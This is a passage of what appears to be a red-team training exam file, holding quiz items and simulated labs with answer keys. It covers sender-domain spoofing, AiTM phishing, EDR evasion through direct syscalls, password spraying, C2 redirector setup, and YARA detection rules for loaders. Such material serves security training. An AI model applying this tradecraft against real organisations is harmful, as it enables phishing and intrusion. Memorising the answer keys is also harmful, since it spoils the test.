          "Overpass-the-hash turns a symmetric key (the NT hash) into a legitimate TGT by performing the normal AS-REQ yourself — the KDC cannot tell it from a real logon. With /ptt the ticket lands in your cache for Kerberos-only tooling (wmiexec.py -k, smbclient -k). Pass-the-ticket needs an existing ticket; a golden ticket requires the krbtgt key specifically; and roasting the account you already own the hash for is pointless.",
      },
    },
    // ---- Q42 scenario: spoofable domain ----
    {
      idx: 42,
      type: "scenario",
      domain: "Phishing Infrastructure",
      points: 20,
      prompt: "HANDS-ON — Read the DNS evidence and decide which sender domain is spoofable.",
      scenario: {
        brief:
          "You are choosing the From domain for an executive-impersonation wave against corp.nordwind.test staff. Your recon notes which mail domains the organization actually uses, and you have DNS answers for each. Pick the domain you can spoof and still pass email authentication at receivers honoring SPF, DKIM and DMARC.",
        artifacts: [
          {
            name: "dig answers (TXT)",
            body:
              "$ dig +short TXT nordwind.test\n" +
              "\"v=spf1 include:_spf.nordwind.test ip4:203.0.113.10 -all\"\n" +
              "\n" +
              "$ dig +short TXT _dmarc.nordwind.test\n" +
              "\"v=DMARC1; p=reject; adkim=s; aspf=s; rua=mailto:dmarc@nordwind.test\"\n" +
              "\n" +
              "$ dig +short TXT nordwindlogistics.test\n" +
              "(no TXT records — the warehouse team's domain, no SPF)\n" +
              "\n" +
              "$ dig +short TXT _dmarc.nordwindlogistics.test\n" +
              "(no records)\n" +
              "\n" +
              "$ dig +short TXT spedition-hansen.test\n" +
              "\"v=spf1 ip4:198.51.100.0/24 ~all\"   (partner, softfail, no DMARC)",
          },
          {
            name: "recon notes",
            body:
              "nordwind.test — corporate mail, hardened (p=reject, strict alignment)\n" +
              "nordwindlogistics.test — warehouse/finance approvals domain (same owners,\n" +
              "  separate organization domain, used for AP approval mails)\n" +
              "spedition-hansen.test — shipping partner, frequently whitelisted by staff",
          },
        ],
        task: "Which domain lets you spoof an internal-seeming sender and still pass authentication checks? (type the domain)",
        format: "Type the domain name only.",
      },
      answer: {
        type: "input",
        accepted: ["nordwindlogistics.test", "nordwindlogistics"],
        explain:
          "nordwindlogistics.test has no SPF and no DMARC record — and because it is a separate organizational domain (not a subdomain), it inherits nothing from nordwind.test's p=reject policy. Mail spoofed from it passes authentication trivially (SPF can't fail for a domain with no policy) while still looking internal to staff who know the brand. nordwind.test rejects on alignment, and DMARC policy discovery means even its subdomains would inherit the org policy.",
      },
    },
    // ---- Q43 dns c2 detection ----
    {
      idx: 43,
      type: "mcq",
      domain: "C2 Infrastructure",
      points: 10,
      prompt:
        "Egress is locked down to HTTP(S) through an inspecting proxy — except DNS, which must flow to internal resolvers. You switch a small foothold beacon to a DNS channel (TXT records under ops.yourdomain.test). Which behavioral signal most endangers the channel?",
      options: [
        "High-volume, high-entropy unique subdomains and NXDOMAIN responses — resolver logs make the tunnel statistically obvious, and DNS security tooling detects it directly",
        "TXT answer payloads exceed 255 bytes and get truncated, corrupting the channel",
        "The beacon resolves from a single client IP, which is indistinguishable from normal browsing",
        "DNS uses UDP, so nothing is ever logged by the resolvers",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A DNS C2 is a statistics problem: every callback is a unique, random-looking label under one zone, spiking NXDOMAIN and TXT volume on the client's resolver — exactly what DNS tunneling detection scores. The 255-byte per-string limit is a real constraint but only shapes encoding (chunking), not detection; and 'single client IP' actually concentrates the anomaly rather than hiding it.",
      },
    },
    // ---- Q44 ntdll unhooking ----
    {
      idx: 44,
      type: "mcq",
      domain: "Evasion & AV Bypass",
      points: 10,
      prompt:
        "Your loader maps a pristine ntdll.dll from KnownDlls (or disk) and routes sensitive calls through its syscall stubs instead of the loaded module's .text section. What does this defeat — and what does it NOT?",
      options: [
        "It defeats user-mode inline hooks the EDR placed in the process's ntdll — your calls reach the kernel unmangled; kernel-mode callbacks, minifilters and ETW telemetry still see the effects",
        "It defeats all kernel-mode visibility, making the process invisible to kernel callbacks",
        "It disables AMSI and ETW in one step because both live in ntdll",
        "It prevents Control Flow Guard from analyzing your indirect calls",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "User-mode hooking works by patching ntdll's exported stubs (NtAllocateVirtualMemory etc.); executing from a clean copy skips the patch entirely. But the EDR's kernel components — process/thread notify routines, object callbacks on cross-process handles, minifilter file visibility — observe the same syscalls regardless of which stub issued them, and AMSI/ETW are separate subsystems. Unhooking is one layer of a multi-layer evasion story.",
      },
    },
    // ---- Q45 practical: yara evasion decision ----
    {
      idx: 45,
      type: "practical",
      domain: "Evasion & AV Bypass",
      points: 30,
      prompt: "Practical lab — pick the loader profile that trips zero YARA rules against the client EDR clone.",
      practical: {
        brief:
          "You must execute the post-exploitation assembly on hosts running 'SentinelCore', whose YARA ruleset and a profile-testing harness are staged on this lab box. Four execution profiles are available; only the one that matches zero rules and survives the hook check earns the validation token. The agent's deep config is root-only.",
        task:
          "Review the staged YARA rules and agent configuration, test the candidate execution profiles with the harness, and capture the validation token from the clean profile.",
        format: "rtd{snake_case_words}",
        env: {
          host: "lab-edr",
          user: "op",
          os: "Ubuntu 22.04 (SentinelCore staging clone)",
          motd: "EV-114 — SentinelCore clone: rules + harness staged",
          files: {
            "/home/op/notes/mission.txt":
              "EDR evasion staging (EV-114):\n" +
              "1. YARA rules staged under /opt/edr/rules/.\n" +
              "2. Agent deep config lives on the EDR mgmt clone:\n" +
              "     ssh op@edr-mgmt-01\n" +
              "   On that box (root-owned): sudo cat /etc/edr/agent.conf\n" +
              "3. Harness: edrtest --profile <name>   (profiles: powershell,\n" +
              "   rundll32, regsvr32, syscalls)\n" +
              "4. Only the profile matching ZERO rules and passing the hook\n" +
              "   check prints the validation token.",
            "/home/op/.bash_history":
              "edrtest --profile rundll32\n" +
              "edrtest --profile syscalls\n" +
              "ssh op@edr-mgmt-01",
            "/opt/edr/README.md":
              "SentinelCore staging clone.\n" +
              "rules/  — YARA rulesets as deployed at the client\n" +
              "edrtest — profile harness: emulates a loader profile and\n" +
              "          reports rule matches + hook status for the payload.",
            "/opt/edr/rules/powershell.yar":
              `rule Encoded_Powershell_CommandLine {
  meta: desc = "powershell -enc base64 staging"
  strings: $a = "-enc" ascii $b = "-EncodedCommand" ascii
  condition: any of them
}
rule AmsiPatch_Bytes {
  meta: desc = "known AmsiScanBuffer patch stubs in injected memory"
  strings: { B8 57 00 07 80 C3 } condition: uint8(0) == 0xB8 and all of them
}
rule PS_Reflective_Loader {
  meta: desc = "reflective .NET loader strings"
  strings: $a = "Invoke-ReflectivePEInjection" ascii wide
  condition: $a
}`,
            "/opt/edr/rules/loaders.yar":
              `rule Rundll32_JS_Rundll {
  meta: desc = "rundll32 executing javascript URI handler"
  strings: $a = "javascript:" ascii $b = "rundll32" ascii
  condition: all of them
}
rule Regsvr32_Squiblydoo {
  meta: desc = "regsvr32 remote scriptlet execution"
  strings: $a = "scrobj.dll" ascii $b = "regsvr32" ascii
  condition: all of them
}
rule Metasploit_Win32_Loader {
  meta: desc = "metsrv stager artifacts"
  strings: $a = "metsrv" ascii $b = { FC E8 82 00 00 00 }
  condition: all of them
}`,
          },
          commands: {
            "edrtest --profile powershell":
              "edrtest v1.4 — profile: powershell (-enc bootstrap)\n" +
              "YARA:  Encoded_Powershell_CommandLine MATCH\n" +
              "YARA:  PS_Reflective_Loader MATCH\n" +
              "hooks: payload reached hooked ntdll stubs — BLOCKED\n" +
              "VERDICT: REJECTED (2 rule matches, hook block)",
            "edrtest --profile rundll32":
              "edrtest v1.4 — profile: rundll32 (js URI handler)\n" +
              "YARA:  Rundll32_JS_Rundll MATCH\n" +
              "hooks: loader partially bypassed\n" +
              "VERDICT: REJECTED (1 rule match)",
            "edrtest --profile regsvr32":
              "edrtest v1.4 — profile: regsvr32 (scrobj.dll scriptlet)\n" +
              "YARA:  Regsvr32_Squiblydoo MATCH\n" +
              "VERDICT: REJECTED (1 rule match)",
            "edrtest --profile syscalls":
              "edrtest v1.4 — profile: syscalls (direct-syscall in-memory loader,\n" +
              "API names XOR-built at runtime, AMSI/ETW patched out-of-band)\n" +
              "YARA:  0/6 rules matched\n" +
              "hooks: bypassed (direct syscalls — agent is user-mode-hooking only)\n" +
              "VERDICT: CLEAN\n" +
              "validation token: rtd{direct_syscalls_clean_loader}",
          },
          systems: [
            {
              host: "edr-mgmt-01",
              user: "op",
              os: "Ubuntu 22.04 (SentinelCore management clone)",
              motd: "edr-mgmt-01 — SentinelCore policy clone (simulated)",
              files: {
                "/home/op/README.txt":
                  "SentinelCore management clone (EV-114).\n" +
                  "The deployed agent deep config is root-owned here:\n" +
                  "  sudo cat /etc/edr/agent.conf\n" +
                  "It declares the interception mode used by the client build.",
                "/var/log/edr/agent.log":
                  "07:14:02 policy sync ok (build 7.2.110)\n" +
                  "07:14:03 yara set active: 6 rules\n" +
                  "07:14:04 hook status: ntdll inline hooks healthy",
              },
              commands: {
                "sudo cat /etc/edr/agent.conf":
                  "# SentinelCore agent — client build 7.2 (EV-114 clone)\n" +
                  "interception: user-mode-hooking (ntdll inline hooks)\n" +
                  "kernel_callback_driver: NOT deployed in this client branch\n" +
                  "amsi: enabled\n" +
                  "etw: enabled\n" +
                  "yara_memory_scan: on every module load",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{direct_syscalls_clean_loader}"],
        explain:
          "The staged rules cover -enc PowerShell bootstraps, rundll32's javascript: handler, and regsvr32's scrobj.dll path — every classic LOLBin profile matches something. The agent's root-only config reveals it is user-mode-hooking only with no kernel callback driver, so the direct-syscall in-memory loader with runtime-built API strings matches zero rules and bypasses the hooks: `edrtest --profile syscalls` returns CLEAN with the token rtd{direct_syscalls_clean_loader}. The engineering lesson: read the defender's actual coverage before choosing tradecraft.",
      },
    },
    // ---- Q46 prt storage ----
    {
      idx: 46,
      type: "mcq",
      domain: "Cloud & Entra ID",
      points: 10,
      prompt:
        "On a hybrid-joined laptop, you have SYSTEM and DPAPI access to the user's context. Where does the material roadtx needs to weaponize a stolen Primary Refresh Token actually live?",
      options: [
        "The PRT is protected via DPAPI in the CloudAP/SSO store, while the accompanying device certificate and transport key (ideally TPM-bound) are combined to prove device identity when redeeming it",
        "The PRT is stored as plaintext in LSASS alongside Kerberos tickets",
        "The PRT is a file in NTDS.dit on the domain controller",
        "The PRT is kept only in the browser's cookie jar and nowhere else",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "CloudAP (the Windows identity provider for Entra) keeps the PRT DPAPI-protected on disk with keys ideally rooted in the TPM; roadtx's flow is to decrypt the PRT blob and pair it with the device certificate + transport key to mint session cookies and tokens. LSASS holds Kerberos material, not the PRT, and the browser cookie is merely one consumer of the SSO state — the durable artifact is the CloudAP store.",
      },
    },
    // ---- Q47 mfa-skipping flows (multi) ----
    {
      idx: 47,
      type: "multi",
      domain: "Cloud & Entra ID",
      points: 10,
      prompt:
        "Which identity attack paths reach a usable Entra ID token WITHOUT the attacker having to satisfy an MFA prompt? (choose 3)",
      options: [
        "Device-code flow — the attacker initiates it and redeems tokens after the victim completes authentication at the device-login page",
        "ROPC (resource-owner password-credential) grant against accounts with no MFA/CA enforcement — password in, token out, no interactive flow",
        "Redemption of a stolen refresh token — the original session's MFA claim carries over into the new tokens",
        "Authorization-code grant with PKCE — the code-verifier math guarantees MFA is skipped",
        "First-party Microsoft applications are structurally exempt from Conditional Access, so any token issued to them skips MFA",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 2],
        explain:
          "Device-code offloads authentication to the victim entirely; ROPC never has an interactive leg at all (which is exactly why CAs that require MFA block it — it works against accounts without that enforcement); and refresh-token replay inherits the MFA claim from the session in which it was issued. PKCE is an anti-code-injection measure with no MFA semantics, and first-party apps are subject to Conditional Access like anything else.",
      },
    },
    // ---- Q48 golden vs silver ----
    {
      idx: 48,
      type: "mcq",
      domain: "Persistence & Trust Abuse",
      points: 10,
      prompt:
        "You hold two keys: the krbtgt NT hash, and separately the NT hash of svc_sqlsvc (an SPN account). What is the practical difference in what you can forge?",
      options: [
        "krbtgt key → forged TGTs (golden tickets) accepted for any service in the domain; service key → forged TGS (silver ticket) honored only by that service, with no KDC involvement at all",
        "krbtgt key forges TGS only; the service key forges TGTs — the names are inverted in tooling",
        "Both keys forge domain-wide TGTs; silver tickets are simply more recent",
        "The service key grants a golden ticket for the SQL host only, so it is strictly more useful",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Golden = TGT signed with the krbtgt key, valid domain-wide because every service trusts the KDC that issued it. Silver = TGS encrypted with the service account's key — usable immediately against that SPN (MSSQLSvc here) with zero KDC traffic, but nothing beyond it, and some PAC-validated flows behave differently since the ticket never passed through the KDC. Both persist until the underlying key changes.",
      },
    },
    // ---- Q49 scenario: cme spray triage ----
    {
      idx: 49,
      type: "scenario",
      domain: "Lateral Movement",
      points: 20,
      prompt: "HANDS-ON — Triage the spray output and name your next foothold.",
      scenario: {
        brief:
          "You swept the app tier with a reused local-admin credential from an earlier engagement phase. Read the output and decide where the credential actually grants administrative access.",
        artifacts: [
          {
            name: "crackmapexec output",
            body:
              "crackmapexec smb 10.20.8.0/24 -u svc_backup -p 'Spring2023!' --local-auth\n" +
              "\n" +
              "SMB  10.20.8.12   445  FILESRV   [-] svc_backup:Spring2023! STATUS_LOGON_FAILURE\n" +
              "SMB  10.20.8.14   445  APP01     [-] svc_backup:Spring2023! STATUS_LOGON_FAILURE\n" +
              "SMB  10.20.8.22   445  WEB01     [+] svc_backup:Spring2023! (admin: False)\n" +
              "SMB  10.20.8.29   445  APP02     [-] svc_backup:Spring2023! STATUS_ACCOUNT_LOCKED_OUT\n" +
              "SMB  10.20.8.31   445  DEV01     [+] svc_backup:Spring2023! (Pwn3d!)\n" +
              "SMB  10.20.8.44   445  LEGACY01  [-] svc_backup:Spring2023! STATUS_LOGON_FAILURE",
          },
          {
            name: "operator cheat-sheet",
            body:
              "CME markers: [+] green = credentials VALID on the host\n" +
              "             (Pwn3d!) = account is in the LOCAL ADMINISTRATORS group\n" +
              "             admin: False = valid logon, no admin rights\n" +
              "Next-stage tools (impacket) go to a host where you are local admin.",
          },
        ],
        task: "Type the IP of the host where this credential grants local administrator rights.",
        format: "Type the IPv4 address only.",
      },
      answer: {
        type: "input",
        accepted: ["10.20.8.31"],
        explain:
          "Two hosts accepted the credential, but only DEV01 (10.20.8.31) shows the `(Pwn3d!)` marker — membership in the local Administrators group — which is what your psexec/wmiexec next stage requires. WEB01 authenticated but without admin rights (useful for enumeration, not execution), and APP02 is now locked out, so any retry there is pure detection signal.",
      },
    },
    // ---- Q50 beacon periodicity ----
    {
      idx: 50,
      type: "mcq",
      domain: "Red Team OPSEC",
      points: 10,
      prompt:
        "The proxy team shares statistics for your beacon's callbacks over 48 hours: mean inter-arrival 60.0 s, standard deviation 0.0 s, n = 2,880. What is the single biggest tell in that summary?",
      options: [
        "The mean is too low for a real user-driven application",
        "Zero variance — perfectly periodic callbacks that correlate the host, the user, and the destination into one statistical signature",
        "The sample size is too small to be statistically meaningful",
        "A standard deviation of exactly zero indicates the proxy is dropping measurements",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "σ=0 across 2,880 intervals is a metronome: no human-driven or update-driven traffic is periodic to the millisecond. Every real service has jitter (user behavior, network latency, retry logic), so perfect periodicity is both trivially detectable and trivially attributable — the fix is high jitter plus sleep aligned to the host's actual usage pattern, accepting the operator cost of slower tasking.",
      },
    },
    // ---- Q51 report structure ----
    {
      idx: 51,
      type: "mcq",
      domain: "Engagement Execution",
      points: 10,
      prompt:
        "The CISO asks for a one-page summary to take to the board, and the SOC asks for reproduction detail. How do you structure the deliverable?",
      options: [
        "Executive summary with business impact and headline risk metrics up front; findings with evidence and step-by-step reproduction in the technical body; raw transcripts, IOCs and tool output in appendices",
        "Full mimikatz transcripts and beacon configs in the executive summary so nothing is hidden",
        "Attack narrative only — findings would overwhelm a board audience",
        "One flat document mixing every audience, sorted by date of discovery",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Reports fail when audiences are mixed: boards fund risk, engineers fix findings, and IR hunts IOCs — so the deliverable layers the same facts three times at different resolution. The exec summary carries impact ('full domain compromise in 4 hours'), the technical body carries the chain and evidence, and the appendix carries the raw material. Anything else either boars the board or starves the SOC.",
      },
    },
    // ---- Q52 lateral phishing ----
    {
      idx: 52,
      type: "mcq",
      domain: "Phishing Infrastructure",
      points: 10,
      prompt:
        "You just took over m.reyes' cloud mailbox (a finance clerk with frequent internal correspondence). Which follow-up gives the best access-to-risk ratio?",
      options: [
        "Internal-to-internal phishing from the trusted mailbox — mail passes SPF/DKIM/DMARC for the real domain, inherits user trust, and never touches the external gateway's policies",
        "External CEO-fraud wave from your look-alike domain to the whole company",
        "Mass external spam to harvest more credentials",
        "Wait for a password-reset email to arrive in the mailbox",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A compromised mailbox is a trusted sender: authentication passes because the mail genuinely comes from the corporate tenant, gateway policies don't apply internally, and the existing conversation threads provide pretext. Targeted internal lures to a handful of high-value colleagues (helpdesk, finance approvers) outperform any external wave on both click-rate and detection risk.",
      },
    },
    // ---- Q53 staged vs stagerless ----
    {
      idx: 53,
      type: "mcq",
      domain: "C2 Infrastructure",
      points: 10,
      prompt:
        "Why does your team prefer a staged payload for phishing at a mature client, despite stagerless being simpler?",
      options: [
        "The delivery artifact stays tiny and generic, and the real capability lives on your infrastructure — so you can rotate or re-tool after a burn without re-sending a single email, at the cost of the staging URL being a single point of failure",
        "Staged payloads are smaller and therefore invisible to EDR memory scanning",
        "Stagers execute faster on the endpoint, which matters for user perception",
        "Staging removes the need for any infrastructure at all",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Separating delivery from capability is operational resilience: the phishing artifact carries almost nothing IOC-able, and when (not if) the staging domain is burned you swap the backend while the already-delivered mail keeps working. The trade is real — the staging URL is a choke point, and any sandbox that follows it gets the full payload — which is why staging paths are randomized, filtered, and rotated per wave.",
      },
    },
    // ---- Q54 constrained delegation ----
    {
      idx: 54,
      type: "mcq",
      domain: "Kerberos Abuse",
      points: 10,
      prompt:
        "svc_backup carries TRUSTED_TO_AUTHENTICATE_FOR_DELEGATION (protocol transition) for cifs/FILESRV.corp.nordwind.test. You compromise svc_backup's key. What does that unlock?",
      options: [
        "S4U2Self + S4U2Proxy: request a service ticket to cifs/FILESRV as ANY principal — including a Domain Admin — without their credentials, unless Protected Users or PAC-signature enforcement blocks use",
        "Read FILESRV's local SAM database over SAMR",
        "AS-REP roast every account that authenticates to FILESRV",
        "Capture unconstrained-delegation TGTs from users who hit FILESRV",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Protocol transition is exactly the 'act as anyone' primitive: S4U2Self mints a forwardable ticket for an arbitrary user to yourself, and S4U2Proxy extends it to the delegated service (cifs/FILESRV). The result is admin-level file access as, say, administrator, with no knowledge of that account. The standing mitigations are Protected Users membership (which refuses S4U) and Kerberos full-suite signing enforcement.",
      },
    },
    // ---- Q55 practical: redirector audit ----
    {
      idx: 55,
      type: "practical",
      domain: "C2 Infrastructure",
      points: 30,
      prompt: "Practical lab — audit the redirector tier to find the live route to the team server and enroll.",
      practical: {
        brief:
          "One of your C2 fronts was sinkholed, so the team server's live route must be verified before tonight's ops. The redirector (Caddy) holds the routing truth; from this ops box you can SSH to it. Operator enrollment goes through the CLI, and the enrollment key is embedded in the live route's config on the redirector.",
        task:
          "Audit the redirector configuration to identify the live front and its route to the team server, recover the enrollment key, and enroll with the operator CLI to capture the engagement marker.",
        format: "rtd{snake_case_words}",
        env: {
          host: "ops-infra",
          user: "op",
          os: "Ubuntu 22.04 (infrastructure console)",
          motd: "EV-114 infra console — C2 tier audit",
          files: {
            "/home/op/infra/topology.md":
              "C2 tier (EV-114):\n" +
              "  target estate -> redirector01 (Caddy, public) -> team server\n" +
              "  (10.20.4.15:8443 — never directly exposed)\n" +
              "  operator enrollment from ops-infra: opcli enroll <key>\n" +
              "  (the key is the X-RTD-Key value from the LIVE route block\n" +
              "   in redirector01's /etc/caddy/Caddyfile)",
            "/home/op/infra/domains.csv":
              "domain,role,status\n" +
              "cdn-metrics.nordwind-cdn.test,redirect front,alive\n" +
              "cdn-static.nordwind-cdn.test,backup front,burned (sinkholed 03-10)\n" +
              "mail-relay.nordwind-cdn.test,phishing relay,alive",
            "/home/op/.bash_history":
              "ssh op@redirector01\n" +
              "opcli enroll",
            "/home/op/infra/notes.md":
              "Redirector is reachable via ssh: ssh op@redirector01\n" +
              "Caddy config: /etc/caddy/Caddyfile on redirector01.\n" +
              "Only one front is still clean — the burned one was sinkholed\n" +
              "by the client's DNS action. The pixel route under the live\n" +
              "front proxies to the team server and is keyed for enrollment.",
            "/home/op/infra/teamserver.profile":
              "http-get {\n" +
              "    set uri \"/assets/pixel-9f2\";\n" +
              "    client { metadata { base64url; header \"X-Session-Id\"; } }\n" +
              "}\n" +
              "# pushed to enrolled beacons only (see opcli)",
          },
          commands: {
            opcli:
              "opcli — operator console (EV-114)\n" +
              "usage: opcli enroll <key>",
            "opcli enroll":
              "[*] verifying key against redirector01 live route...\n" +
              "[+] key accepted (X-RTD-Key match on cdn-metrics front)\n" +
              "[+] beacon profile pushed (uri /assets/pixel-9f2)\n" +
              "[+] operator enrolled\n" +
              "engagement marker: rtd{redirector_route_enrolled}",
          },
          systems: [
            {
              host: "redirector01",
              user: "op",
              os: "Ubuntu 22.04 (Caddy 2.7 edge)",
              motd: "redirector01 — EV-114 public edge (simulated)",
              files: {
                "/etc/caddy/Caddyfile":
                  `# EV-114 public fronts
# live front — route below proxies to the team server
cdn-metrics.nordwind-cdn.test {
    root * /var/www/metrics
    file_server
    @team path /assets/pixel-9f2*
    handle @team {
        # team server origin (never public)
        reverse_proxy 10.20.4.15:8443
        # operator enrollment key is checked on this route:
        #   X-RTD-Key: rtdev114-7f3a
    }
}

# burned front — client sinkholed the domain, do not use
cdn-static.nordwind-cdn.test {
    respond "Service unavailable" 503
}`,
                "/home/op/redirector-notes.md":
                  "Fronts: cdn-metrics (live), cdn-static (burned/sinkholed).\n" +
                  "The pixel route carries the enrollment key in the\n" +
                  "X-RTD-Key header check — see Caddyfile comments.\n" +
                  "Team server 10.20.4.15:8443 receives only proxied traffic.",
                "/var/log/caddy/access.log":
                  "203.0.113.7 - [11/Mar/2024:22:14:02] \"GET /metrics/ HTTP/1.1\" 200 1043\n" +
                  "10.20.4.22 - [11/Mar/2024:22:14:31] \"GET /assets/pixel-9f2 HTTP/1.1\" 200 431\n" +
                  "203.0.113.99 - [11/Mar/2024:22:15:10] \"GET /admin HTTP/1.1\" 404 -",
                "/var/www/metrics/index.html":
                  "<!doctype html>\n" +
                  "<html><head><title>Nordwind CDN Metrics</title></head>\n" +
                  "<body><h1>metrics portal</h1><p>internal telemetry front</p></body></html>",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{redirector_route_enrolled}"],
        explain:
          "The Caddyfile on redirector01 shows the burned cdn-static front answering 503 and the live cdn-metrics front whose `/assets/pixel-9f2*` route proxies to the team server at 10.20.4.15:8443 — with the enrollment key `rtdev114-7f3a` documented in the route's header check. Returning to ops-infra, `opcli enroll rtdev114-7f3a` verifies the key against the live route and prints the marker rtd{redirector_route_enrolled}. Auditing the edge before an op is how you avoid pushing beacons through a sinkholed front.",
      },
    },
    // ---- Q56 payload metadata ----
    {
      idx: 56,
      type: "mcq",
      domain: "Phishing Infrastructure",
      points: 10,
      prompt:
        "Your designer hands over the lure document. Embedded metadata shows Author 'R. Kowalski', template path C:\\Users\\rkowalski\\..., and last-saved-by your firm's internal file share. Before delivery you:",
      options: [
        "Scrub every metadata field (author, company, template paths, revision IDs, hidden text, tracked changes, embedded thumbnails) so the artifact cannot be attributed to your organization",
        "Password-protect the document — encryption hides the metadata from the gateway",
        "Convert it to PDF only — PDFs carry no metadata",
        "Leave it — recipients and detonation sandboxes never read document properties",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Document metadata is a direct attribution link to your team and its infrastructure; OPSEC reviews exist to strip it along with hidden text and tracked changes. A password does not scrub embedded properties, PDFs carry their own rich metadata (producer, author), and sandboxes absolutely harvest these fields — an unattributable lure is a per-engagement requirement, not a nicety.",
      },
    },
    // ---- Q57 aitm-defeatable factors (multi) ----
    {
      idx: 57,
      type: "multi",
      domain: "Phishing Infrastructure",
      points: 10,
      prompt:
        "Your AiTM reverse-proxy phishing kit (evilginx-class) sits in front of the corp.nordwind.test SSO portal. Which authentication factors can it realistically capture or relay in real time? (choose 3)",
      options: [
        "Passwords typed into the proxied form",
        "TOTP codes generated from the victim's authenticator app",
        "Push approvals the victim taps while on the proxy page",
        "FIDO2/WebAuthn assertions, because the origin check passes against your look-alike domain",
        "Smartcard client certificates, because the TLS proxy re-exports the private key to the victim's browser",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 2],
        explain:
          "An AiTM proxy sits between the user and the real portal: passwords, TOTP codes and push approvals all pass through (or are approved by) the victim during a session the proxy then steals wholesale via its session cookie. FIDO2 resists because WebAuthn assertions are bound to the true origin/RP ID — the proxy's look-alike domain fails that check — and smartcard keys never leave the victim's hardware, so no re-export ever occurs.",
      },
    },
    // ---- Q58 psexec telemetry ----
    {
      idx: 58,
      type: "mcq",
      domain: "Lateral Movement",
      points: 10,
      prompt:
        "After your remote-exec run, the target's System log shows:\n\n```\nEventID 7045 — Service Control Manager\n  Service Name:    PSEXESVC\n  Service Type:    user mode service (!share)\n  Image Path:      %SystemRoot%\\PSEXESVC.EXE\n```\n\nWhy did that happen, and what avoids it?",
      options: [
        "PsExec-style execution installs and starts a service, then talks over a named pipe — the 7045 service-install event is the giveaway, and WMI/WinRM-based execution avoids it entirely",
        "PsExec created a scheduled task, which Windows reports as 7045",
        "7045 is a Sysmon event fired on every new process — it fires for any lateral movement",
        "The EDR forged the event to bait the operator into revealing tooling",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "PsExec's mechanics are SCM service install + named-pipe communication, and 7045 (a default Windows event, not Sysmon) is one of the oldest, most reliable lateral-movement detections. WMI (wmiexec) and WinRM (PSRP) execute inside existing OS facilities with no service creation — trading the 7045 signal for WMI-Activity/4648 telemetry instead.",
      },
    },
    // ---- Q59 scenario: kerberoast in dc logs ----
    {
      idx: 59,
      type: "scenario",
      domain: "Persistence & Trust Abuse",
      points: 20,
      prompt: "HANDS-ON — Read the DC's security log and identify the compromised account.",
      scenario: {
        brief:
          "During a purple-team debrief, the SOC hands you five forwarded events from DC01. Someone performed an offline cracking attack against service accounts. Identify the requesting (compromised) account and what the key field combination tells you.",
        artifacts: [
          {
            name: "DC01 security log (forwarded events)",
            body:
              "EventID 4769 — Kerberos Service Ticket Request (DC01)\n" +
              "  Account Name: k.weise   Service Name: svc_backup   Ticket Encryption: 0x17   Client Address: 10.20.4.22\n" +
              "EventID 4769 — k.weise → svc_sqlsvc   Ticket Encryption: 0x17   Client Address: 10.20.4.22\n" +
              "EventID 4769 — k.weise → svc_web      Ticket Encryption: 0x17   Client Address: 10.20.4.22\n" +
              "EventID 4769 — k.weise → svc_erp       Ticket Encryption: 0x17   Client Address: 10.20.4.22\n" +
              "EventID 4769 — k.weise → svc_print     Ticket Encryption: 0x17   Client Address: 10.20.4.22\n" +
              "(all five within 42 seconds)",
          },
        ],
        task: "Type the account name that was used to perform the attack (the compromised requesting account).",
        format: "Type the account name only (e.g. first.last).",
      },
      answer: {
        type: "input",
        accepted: ["k.weise"],
        explain:
          "k.weise is the single requesting principal behind a rapid burst of TGS requests for five different SPN accounts, all with etype 0x17 (RC4) — the Kerberoasting fingerprint (encryption downgrade plus multi-SPN sweep from one client). The service accounts were the targets; k.weise is the compromised identity the operator rode in on, and it should be the first credential reset.",
      },
    },
    // ---- Q60 direct syscalls ----
    {
      idx: 60,
      type: "mcq",
      domain: "Evasion & AV Bypass",
      points: 10,
      prompt:
        "Your loader resolves syscall numbers at runtime and invokes them directly from its own stubs, never calling ntdll exports. What does this bypass, and what still sees you?",
      options: [
        "User-mode inline hooks in ntdll — but kernel callbacks, ETW providers and cross-view analysis still observe the underlying operations and their effects",
        "Everything user-mode and kernel-mode: direct syscalls are invisible to EDR",
        "Only 32-bit WOW64 processes, which have no syscall stubs",
        "Signature scanning only — hooks still intercept the calls later in the flow",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Direct syscalls skip the patched ntdll stubs, defeating user-mode interposition — the classic unhooking complement. But the syscall still enters the kernel where process/thread notification callbacks, object-registration callbacks (LSASS handle requests!) and ETW-based telemetry record the same operations. Stubs, stack traces from your custom stub, and unbacked memory regions are themselves detection surface — direct syscalls are not a cloak.",
      },
    },
    // ---- Q61 forest trust boundary ----
    {
      idx: 61,
      type: "mcq",
      domain: "Engagement Execution",
      points: 10,
      prompt:
        "Fleeing detection, you notice corp.nordwind.test holds a bidirectional forest trust with hansen-fixtures.test, a vendor forest. Your DA credentials work there, and a juicy file server is one hop beyond the trust. Your ROE scopes corp.nordwind.test only. Correct action?",
      options: [
        "Stop at the trust boundary: pursuing the vendor forest is out of scope — document the trust as a findings item (credential exposure across the trust) and continue inside the agreed scope",
        "Continue — trusts are part of the domain's attack surface and therefore implicitly authorized",
        "Ask the vendor's IT contact informally on LinkedIn for permission",
        "Disable the trust from the compromised DC to 'prove impact' on your own initiative",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A trust is a real exposure — and a hard authorization boundary. Crossing into another organization's forest is out of scope regardless of how reachable it is; the professional move is to demonstrate that DA-level credentials WOULD traverse (without doing it), document it as a risk, and let the client engage the vendor through their own channels. Tampering with the trust unilaterally is a destructive out-of-scope action.",
      },
    },
    // ---- Q62 scenario: burned implant mistakes ----
    {
      idx: 62,
